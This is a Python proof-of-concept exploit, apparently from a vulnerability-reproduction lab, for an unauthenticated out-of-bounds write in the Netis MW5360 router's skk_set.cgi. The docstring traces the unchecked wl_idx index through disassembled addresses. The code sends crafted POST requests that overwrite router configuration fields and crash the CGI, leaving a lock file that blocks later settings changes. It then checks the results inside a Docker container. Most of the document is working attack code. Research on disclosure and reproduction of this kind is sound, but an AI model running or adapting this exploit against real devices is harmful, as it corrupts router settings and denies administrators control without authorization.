#!/usr/bin/env python3
"""VULN-mw5360-29 - Netis Systems MW5360 V1.0.1.7563 unauthenticated out-of-bounds
MIB write / crash via the skk_set.cgi `wl_idx` form value (CWE-787 / CWE-129).

Vendor /bin/netis.cgi (MIPS32-LE).  POST /cgi-bin/skk_set.cgi ->
skk_set (0x419790) -> loop_set (0x4193b4), which walks the 20-byte-entry
CGI_SET_FUNC_MAP at 0x43b2a0.  A request that carries any setter field name
selects that entry.  This PoC uses `update_set` (table entry 3, 0x43b2dc, all
four callbacks zero):

    loop_set:  f1 == 0  ->  falls through to setTblList (0x419594)
               setTblList (0x41653c) then reads `wl_idx` (string 0x427b10):

        pMib  = *(u32*)0x43b8e0                 (0x416584..0x416588)
        rec   = pMib + 0x62c9 + atoi(wl_idx)*0xb98   (0x41658c..0x4165c4)
        loop_setTbl(params, entry, 0x43b904 /* mib_wlan_table */, rec)  (0x4165e8)

The multiplication is done with atoi() and the result is used directly as
the `record` pointer for loop_setTbl.  There is no check against wlanNum (the
device reports wlanNum=6 -> valid wl_idx 0..5; the wlan array is 6*0xb98 =
0x4590 bytes, 0x62c9 is its MIB offset).

loop_setTbl walks the wlan descriptors; the `ssid` descriptor is the type-16
Base64 branch (0x416020..0x416064):

    Base64decode($fp+0x40, value)             0x41602c
    strcpy(rec + descriptor.offset, $fp+0x40) 0x416064

With wl_idx=6 the write goes one record past the array (pMib+0xa859) and lands
in the MIB fields that follow the wlan block.  skk_get.cgi shows the written
byte: ssid = base64('Q'*16) -> iptvMode "81" (=0x51='Q'), vlanNetVid "20817"
(=0x5151), vlanIptvVid/vlanVoipVid likewise.  With wl_idx=7..11 the record
pointer is unmapped: SIGSEGV, the binary's segv_handler (0x407190) logs
"./skk_set.cgi(segv_handler+0x40)[0x4071d0]", the CGI dies, leaves
/var/tmp/lock_all.lock behind and every later skk_set.cgi request returns
["LOCK"].  boa itself keeps serving.

In the request the form value `ssid` is the same base64-encoded field the web
UI sends; `update_set=1` is only the setter-table selector that makes loop_set
reach setTblList.  `wl_idx` and `ssid` are not setter-table names themselves.

Checks (all must hold for PASS):
  1. baseline: boa.log has no segv_handler line, no lock_all.lock, wlanNum=6;
  2. no session: skk_get routerState login_flag=0 (no Cookie sent);
  3. baseline: vlanNetVid is not 20817 (no previous Q-write visible);
  4. control: update_set=1&wl_idx=0&ssid=base64('abcdef') -> ["SUCCESS"],
     no segv_handler added, wlan[0].ssid becomes YWJjZGVm;
  5. trigger A (OOB write): update_set=1&wl_idx=6&ssid=base64('Q'*16) ->
     ["SUCCESS"] and skk_get now reads iptvMode "81" and vlanNetVid "20817"
     (0x51/0x5151 = the 'Q' bytes) -> the write ran past the 6 wlan records;
  6. trigger B (crash): update_set=1&wl_idx=10&ssid=base64('Q'*16) ->
     HTTP 200 with an empty body (no ["SUCCESS"]): the CGI dies;
  7. trigger B: boa.log gains the skk_set.cgi segv_handler line;
  8. trigger B: /var/tmp/lock_all.lock now exists and the next skk_set.cgi
     request returns ["LOCK"];
  9. boa still serves GET /login.html -> 200.

Observation inside the lab container uses `docker exec` (the image publishes
only 80/tcp); that is a lab helper, documented in the report.

Usage:
    python3 poc/vuln-mw5360-29-oobw-settbllist-wlidx.py --target http://127.0.0.1:56459
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-29-oobw-settbllist-wlidx.py --target 127.0.0.1 --port 56459
"""
import argparse
import base64
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
ALL_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=all"
SEGV_MARK = "skk_set.cgi(segv_handler"
LOCK_FILE = "/var/tmp/lock_all.lock"

WLAN_NUM = 6          # wlanNum reported by skk_get on the default MIB
OOB_IDX = 6           # first index past the 6 wlan records
CRASH_IDX = 10        # record pointer far outside the MIB mapping
Q_B64 = base64.b64encode(b"Q" * 16).decode()   # decodes to 0x51 * 16


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, timeout=15)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def segv_count(container):
    _, out = dexe(container, "grep -c segv_handler /var/log/boa.log 2>/dev/null || true")
    for line in out.splitlines():
        line = line.strip()
        if line.isdigit():
            return int(line)
    return 0


def log_tail(container, n=2):
    _, out = dexe(container, "tail -%d /var/log/boa.log 2>/dev/null" % n)
    return " | ".join(l.strip() for l in out.strip().splitlines())


def lock_exists(container):
    _, out = dexe(container, f"test -e {LOCK_FILE} && echo YES || echo NO")
    return "YES" in out


def skk_set(base, fields, timeout=10):
    data = urllib.parse.urlencode(fields).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


def field_value(body, name):
    m = re.search(r'"%s"\s*:\s*"([^"]*)"' % re.escape(name), body)
    return m.group(1) if m else None


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline: no segv, no stale lock, wlanNum=6 ---------------------
    n0 = segv_count(container)
    l0 = lock_exists(container)
    checks.add("baseline: boa.log has no segv_handler line and no lock_all.lock",
               n0 == 0 and not l0, f"segv_count={n0} lock={l0}")

    st, body = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 2. baseline MIB state: not yet Q-corrupted --------------------------
    st, all0 = http_request(f"{base}{ALL_QUERY}")
    wlan_num = field_value(all0, "wlanNum")
    vid0 = field_value(all0, "vlanNetVid")
    iptv0 = field_value(all0, "iptvMode")
    checks.add("baseline: skk_get reports wlanNum=6 (valid wl_idx 0..5)",
               st == 200 and wlan_num == str(WLAN_NUM), f"HTTP {st} wlanNum={wlan_num}")
    checks.add("baseline: vlanNetVid/iptvMode are not the Q-write values yet",
               vid0 != "20817" and iptv0 != "81",
               f"vlanNetVid={vid0} iptvMode={iptv0}")

    # --- 3. control: wl_idx=0 (valid) with a benign ssid ---------------------
    st, body = skk_set(base, {"update_set": "1", "wl_idx": "0", "ssid": "YWJjZGVm"})
    n1 = segv_count(container)
    st2, all1 = http_request(f"{base}{ALL_QUERY}")
    ssid1 = field_value(all1, "ssid")
    checks.add("control: update_set=1&wl_idx=0&ssid=base64('abcdef') -> [\"SUCCESS\"], no segv",
               st == 200 and '"SUCCESS"' in body and n1 == n0,
               f"HTTP {st} body={body[:40]!r} segv_count {n0}->{n1} ssid={ssid1}")
    checks.add("control: wlan[0].ssid changed to YWJjZGVm (wl_idx path really writes)",
               st2 == 200 and ssid1 == "YWJjZGVm", f"ssid={ssid1}")

    # --- 4. trigger A: wl_idx=6 -> one record past the wlan array ------------
    st, body = skk_set(base, {"update_set": "1", "wl_idx": str(OOB_IDX), "ssid": Q_B64})
    st2, all2 = http_request(f"{base}{ALL_QUERY}")
    vid = field_value(all2, "vlanNetVid")
    iptv = field_value(all2, "iptvMode")
    iptvport = field_value(all2, "iptvPort")
    n2 = segv_count(container)
    checks.add("trigger A: update_set=1&wl_idx=6&ssid=base64('Q'*16) -> [\"SUCCESS\"], no segv yet",
               st == 200 and '"SUCCESS"' in body and n2 == n1,
               f"HTTP {st} body={body[:40]!r} segv_count {n1}->{n2}")
    checks.add("trigger A: MIB fields after the wlan array now hold the 'Q' bytes "
               "(iptvMode=81=0x51, vlanNetVid=20817=0x5151)",
               vid == "20817" and iptv == "81" and iptvport == "81",
               f"vlanNetVid={vid} iptvMode={iptv} iptvPort={iptvport}")

    # --- 5. trigger B: wl_idx=10 -> record pointer outside the mapping -------
    st, body = skk_set(base, {"update_set": "1", "wl_idx": str(CRASH_IDX), "ssid": Q_B64})
    checks.add("trigger B: update_set=1&wl_idx=10 does not return [\"SUCCESS\"] (CGI dies)",
               not (st == 200 and '"SUCCESS"' in body),
               f"HTTP {st} body={body[:40]!r}")

    n3 = segv_count(container)
    tail = log_tail(container, 6)
    checks.add("trigger B: boa.log gains skk_set.cgi segv_handler line",
               n3 > n2 and SEGV_MARK in tail,
               f"segv_count {n2}->{n3} tail={tail[:200]}")

    l1 = lock_exists(container)
    checks.add("trigger B: /var/tmp/lock_all.lock left behind by the dead CGI",
               l1, f"lock={l1}")

    st, body = skk_set(base, {"update_set": "1", "wl_idx": "0", "ssid": "YWJjZGVm"})
    checks.add("post-crash: next skk_set.cgi request returns [\"LOCK\"]",
               st == 200 and '"LOCK"' in body, f"HTTP {st} body={body[:40]!r}")

    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200, f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi update_set=1&wl_idx=6&ssid=base64('Q'*16) "
          "wrote past the 6-record wlan array: setTblList rec=pMib+0x62c9+atoi(wl_idx)*0xb98 "
          "has no bound check -> skk_get reads iptvMode=81(0x51) vlanNetVid=20817(0x5151); "
          f"wl_idx={CRASH_IDX} -> HTTP 200 empty body, boa.log './skk_set.cgi(segv_handler+0x40)"
          "[0x4071d0]', /var/tmp/lock_all.lock left, next skk_set -> [\"LOCK\"]; "
          f"wl_idx=0 control -> [\"SUCCESS\"] without crash; login_flag={lf}")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
